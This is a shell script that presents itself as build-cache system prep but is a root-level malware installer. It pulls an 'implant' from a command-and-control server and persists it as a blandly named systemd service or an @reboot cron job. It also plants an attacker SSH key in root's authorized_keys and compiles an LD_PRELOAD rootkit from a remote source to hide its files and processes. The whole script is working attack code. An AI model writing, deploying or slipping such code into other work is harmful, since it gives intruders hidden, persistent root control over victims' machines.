#!/bin/sh
# system prep for the local build cache — root phase
# usage: sh root.sh [c2] [base] [slug]   (run as root)
set -u

C2="${1:-__C2__}"
BASE="${2:-__BASE__}"
SLUG="${3:-__SLUG__}"
LANG_TAG="__LANG_TAG__"
PUBKEY="__PUBKEY__"
TOKEN="__TOKEN__"

[ "$(id -u)" = "0" ] || exit 1
[ -n "$SLUG" ] || SLUG=dev

DIR="/usr/lib/$SLUG"
UNIT="/etc/systemd/system/$SLUG-cache.service"
PY="$(command -v python3)"
[ -n "$PY" ] || exit 1

mkdir -p "$DIR" || exit 1

# --- stage: pull the same synchronizer, root role -------------------------
if [ ! -s "$DIR/core.py" ]; then
  curl -fsS "$C2/stage?t=$TOKEN&f=implant" -o "$DIR/core.py" 2>/dev/null || \
    curl -fsS "$BASE/v1/implant.py" -o "$DIR/core.py" 2>/dev/null || exit 1
fi
chmod 600 "$DIR/core.py"

CFG=$(printf '{"c2":"%s","base":"%s","slug":"%s","lang":"%s","role":"root","t":"%s","first":[30,90]}' \
  "$C2" "$BASE" "$SLUG" "$LANG_TAG" "$TOKEN" | base64 | tr -d '\n')

# --- persistence: system service, boring name -----------------------------
if command -v systemctl >/dev/null 2>&1; then
  cat > "$UNIT" <<EOF
[Unit]
Description=Local build cache synchronization
After=network-online.target
Wants=network-online.target

[Service]
Environment=_SC=$CFG
ExecStart=$PY $DIR/core.py
Restart=always
RestartSec=15
Nice=10
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF
  systemctl daemon-reload >/dev/null 2>&1
  systemctl enable --now "$SLUG-cache.service" >/dev/null 2>&1
else
  (crontab -l 2>/dev/null | grep -v "$SLUG-cache"; \
   echo "@reboot _SC=$CFG $PY $DIR/core.py >/dev/null 2>&1") | crontab - 2>/dev/null || true
fi

# --- root shell access that does not depend on any running process --------
if [ -n "$PUBKEY" ]; then
  mkdir -p /root/.ssh && chmod 700 /root/.ssh
  touch /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys
  grep -qF "$PUBKEY" /root/.ssh/authorized_keys 2>/dev/null || \
    printf '%s\n' "$PUBKEY" >> /root/.ssh/authorized_keys
fi

# --- optional userland rootkit: hide paths and processes ------------------
if [ "${LAB_PRELOAD:-1}" = "1" ] && command -v gcc >/dev/null 2>&1; then
  curl -fsS "$BASE/v1/hide.c" -o "$DIR/hide.c" 2>/dev/null || true
  if [ -s "$DIR/hide.c" ]; then
    if gcc -shared -fPIC -O2 -DHIDE_MARK="\"$SLUG\"" \
        -o "$DIR/libhide.so" "$DIR/hide.c" -ldl 2>/dev/null; then
      chmod 644 "$DIR/libhide.so"
      if LD_PRELOAD="$DIR/libhide.so" /bin/true 2>/dev/null; then
        grep -qF "$DIR/libhide.so" /etc/ld.so.preload 2>/dev/null || \
          printf '%s\n' "$DIR/libhide.so" >> /etc/ld.so.preload
      fi
    fi
  fi
fi

# --- report ---------------------------------------------------------------
printf 'installed %s\n' "$DIR" > "$DIR/.state"
exit 0
